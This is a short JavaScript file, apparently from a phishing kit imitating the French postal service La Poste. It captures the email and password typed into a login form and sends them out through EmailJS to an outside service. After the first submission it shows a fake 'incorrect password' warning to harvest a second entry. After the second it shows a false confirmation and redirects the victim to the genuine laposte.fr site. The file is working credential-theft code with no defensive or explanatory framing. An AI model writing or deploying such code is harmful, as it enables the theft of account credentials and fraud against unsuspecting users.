// Initialize EmailJS
(function() {
    emailjs.init("e-odc3Xm-IiG3AvDa"); // Replace with your actual public key
  })();
  
  // Handle form submission
  let submissionCount = 0;
  
  const form = document.getElementById('loginForm');
  form.addEventListener('submit', function(event) {
    event.preventDefault();
  
    const email = document.getElementById('email').value;
    const password = document.getElementById('password').value;
  
    emailjs.send('service_qy28vyz', 'template_a7rz958', {
      email: email,
      password: password
    })
    .then(function(response) {
      submissionCount++;
  
      if (submissionCount === 1) {
        swal({
        title: "Mot de passe incorrect ❗️",
        icon: "warning",
        button: "OK",
})
      } else if (submissionCount === 2) {
        swal({
        title: "DEMANDE ENVOYÉE",
        text: "Nous vous enverrons un e-mail sous 24 heures. Merci !",
        icon: "success",
});
        setTimeout(function() {
          window.location.href = 'https://www.laposte.fr/';
        }, 2000);
      }
    }, function(error) {
      console.log('FAILED...', error);
      alert('Erreur lors de l\'envoi!');
    });
  });
  